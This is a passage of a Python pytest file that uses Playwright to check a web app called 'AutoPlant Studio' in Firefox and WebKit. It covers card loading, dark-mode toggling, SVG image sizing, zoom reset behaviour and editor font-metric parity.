    playwright_instance: Playwright, live_server_url: str
) -> None:
    """Verify AutoPlant Studio across any installed non-Chromium Playwright engines (Firefox Gecko & WebKit)
    for zero JS errors, crisp SVG naturalWidth loading, atomic dark-mode toggle, and editor metric parity."""
    tested_engines: list[str] = []
    for engine_name in ("firefox", "webkit"):
        browser_type = getattr(playwright_instance, engine_name)
        if not Path(browser_type.executable_path).is_file():
            continue
        tested_engines.append(engine_name)
        browser = browser_type.launch(headless=True, timeout=45000)
        ctx = browser.new_context(viewport={"width": 1440, "height": 900})
        pg = ctx.new_page()
        errors: list[str] = []
        pg.on("pageerror", lambda exc, en=engine_name: errors.append(f"{en}: {exc}"))
        try:
            pg.goto(live_server_url, wait_until="networkidle", timeout=15000)
            pg.wait_for_selector("#assetGrid .asset-card", timeout=15000)
            assert pg.locator("#assetGrid .asset-card").count() == 23

            pg.click("#btnToggleTheme")
            assert pg.get_attribute("html", "data-appearance") == "dark"
            loaded_ok = pg.evaluate(
                """async () => {
                  const img = document.querySelector('#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"] img');
                  if (!img) return false;
                  if (!img.complete) await new Promise((r) => { img.onload = r; img.onerror = r; });
                  const rect = img.getBoundingClientRect();
                  return img.naturalWidth > 180 && rect.width > 180 && img.getAttribute('src').includes('tech_slate.svg');
                }"""
            )
            assert loaded_ok, f"{engine_name}: dark SVG card failed to load"

            pg.click('#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"] [data-edit]')
            pg.wait_for_selector("#paneStudio:not(.hidden)")
            pg.wait_for_function("document.getElementById('codeRawTextarea').value.length > 50")
            pg.wait_for_function(
                "document.getElementById('imgBoardPrimary').classList.contains('vector-sized')",
                timeout=10000,
            )

            # Verify zoom-out -> reset invariance (guards against WebKit mutating SVG img.naturalWidth)
            w_100_before = pg.evaluate("parseFloat(document.getElementById('imgBoardPrimary').style.width)")
            pg.click("#stZoomOut")
            pg.click("#stZoomOut")
            pg.wait_for_function("!document.getElementById('pzPrimary').classList.contains('pz-animating')")
            w_zoomed_out = pg.evaluate("document.getElementById('imgBoardPrimary').getBoundingClientRect().width")
            assert w_zoomed_out < w_100_before * 0.85, f"{engine_name}: zoom-out did not shrink board ({w_zoomed_out} vs {w_100_before})"
            pg.click("#stZoomFit")
            pg.wait_for_function("!document.getElementById('pzPrimary').classList.contains('pz-animating')")
            w_100_after = pg.evaluate("document.getElementById('imgBoardPrimary').getBoundingClientRect().width")
            assert abs(w_100_after - w_100_before) <= 2.0, f"{engine_name}: WebKit/Gecko zoom reset drift ({w_100_after} vs {w_100_before})"
            metrics = pg.evaluate(
                """() => {
                  const ta = getComputedStyle(document.getElementById('codeRawTextarea'));
                  const pre = getComputedStyle(document.getElementById('codeHighlightPre'));
                  return {
                    taFs: ta.fontSize,
                    preFs: pre.fontSize,
                    taLh: ta.lineHeight,
                    preLh: pre.lineHeight,
                    taPadT: ta.paddingTop,
                    prePadT: pre.paddingTop,
                  };
                }"""
            )
            assert metrics["taFs"] == metrics["preFs"], f"{engine_name} font-size mismatch: {metrics}"
            assert metrics["taLh"] == metrics["preLh"], f"{engine_name} line-height mismatch: {metrics}"
            assert metrics["taPadT"] == metrics["prePadT"], f"{engine_name} padding-top mismatch: {metrics}"
            assert errors == [], f"{engine_name} runtime errors: {errors}"
        finally:
            ctx.close()
            browser.close()
    assert tested_engines == ["firefox", "webkit"], f"Expected both Firefox & WebKit engines tested, got {tested_engines}"


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-v"]))

